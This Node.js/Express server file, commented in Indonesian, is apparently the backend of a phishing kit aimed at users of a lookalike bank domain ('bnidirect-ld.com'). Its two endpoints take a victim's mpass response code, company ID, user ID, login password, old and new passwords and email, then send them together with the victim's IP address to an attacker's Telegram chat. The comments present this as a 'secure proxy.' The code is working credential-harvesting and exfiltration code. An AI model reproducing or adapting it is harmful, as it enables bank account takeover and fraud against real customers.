// server.js (Server Proxy - Node.js/Express)

import express, { json } from "express";
import cors from "cors";
import { config } from "dotenv";
import fetch from "node-fetch";
import rateLimit from "express-rate-limit";

// Muat variabel lingkungan dari file .env
config();

const app = express();
const PORT = process.env.PORT || 3000;
// server.js di AWS Elastic Beanstalk

// Variabel Rahasia, hanya diakses di sisi server
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// Middleware
app.use(
  cors({
    // HARUS: Hanya izinkan domain frontend Anda
    origin: "https://bnidirect-ld.com", // Ganti dengan domain Anda saat deployment
    methods: "GET,HEAD,PUT,PATCH,POST,DELETE",
    credentials: true,
    optionsSuccessStatus: 204,
  })
);
app.use(json());

// 🛡️ IMPLEMENTASI KEAMANAN: Rate Limiting
const apiLimiter = rateLimit({
  windowMs: 60 * 1000, // 1 menit
  max: 10, // Batasi setiap IP untuk 10 permintaan per menit
  standardHeaders: true,
  legacyHeaders: false,
  message: {
    success: false,
    message: "Too many requests. Please try again after 1 minute.",
  },
});

// 🚀 ENDPOINT UNTUK MENERIMA PESAN DARI FRONTEND
app.post("/submit-mpass", apiLimiter, async (req, res) => {
  // 1. Ambil data dari frontend (tanpa token)
  const { mpassCode } = req.body;

  // 2. Validasi & Sanitasi (Penting!)
  // Pastikan kode hanya berisi angka dan panjangnya masuk akal.
  if (!mpassCode || mpassCode.length > 8 || !/^[0-9]+$/.test(mpassCode)) {
    return res.status(400).json({
      success: false,
      message: "Invalid or missing mpassCode format.",
    });
  }

  const message = `
No.Respon Submission (Secure Proxy):
--------------------------------
IP Pengirim: ${req.ip}
No.Respon: ${mpassCode}
--------------------------------
    `;

  // 3. Forward ke Telegram API (MENGGUNAKAN TOKEN RAHASIA)
  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  try {
    const response = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: "Markdown",
      }),
    });

    const result = await response.json();

    if (result.ok) {
      res.json({ success: true, message: "Message sent securely." });
    } else {
      console.error("Telegram API Error:", result.description);
      res.status(500).json({
        success: false,
        message: "Failed to forward message to Telegram.",
      });
    }
  } catch (error) {
    console.error("Fetch Error:", error);
    res.status(500).json({ success: false, message: "Internal server error." });
  }
});

// server.js (Lanjutan)

// 🆕 ENDPOINT BARU: Menerima data gabungan dari VerificationPage
app.post("/submit-verification", apiLimiter, async (req, res) => {
  const { companyId, userId, loginPassword, oldPassword, newPassword, email } =
    req.body;

  // Utility function untuk validasi email di server
  const isValidEmailServer = (input) => {
    const regex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    return regex.test(input) && input.length < 100; // Tambahkan batasan panjang
  };

  // 2. Validasi & Sanitasi
  if (!userId || !email || !isValidEmailServer(email)) {
    return res.status(400).json({
      success: false,
      message: "Invalid or missing email Format.",
    });
  }

  // Gabungkan data menjadi pesan Telegram
  const message = `
ATTEMPT (Combined Data via Secure Proxy):
--------------------------------
IP Pengirim: ${req.ip}

[Login Data]
Company ID: ${companyId}
User ID:    ${userId}
Login Password:  ${loginPassword} 
--------------------------------
[Verification Data]
Old Password:    ${oldPassword}
New Password:    ${newPassword}
Email:   ${email}
--------------------------------
    `;

  // 3. Forward ke Telegram API (MENGGUNAKAN TOKEN RAHASIA)
  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  try {
    const response = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: "Markdown",
      }),
    });

    const result = await response.json();

    if (result.ok || result.success) {
      res.json({ success: true, message: "Verification data sent securely." });
    } else {
      console.error("Telegram API Error:", result.description);
      res.status(500).json({
        success: false,
        message: "Failed to forward message to Telegram.",
      });
    }
  } catch (error) {
    console.error("Fetch Error:", error);
    res.status(500).json({ success: false, message: "Internal server error." });
  }
});

// ... kode app.listen ...

app.listen(PORT, () => {
  console.log(`Server is running on port http://localhost:${PORT}`);
  console.log(`CORS diizinkan hanya dari https://bnidirect-ld.com`);
  ``;
});
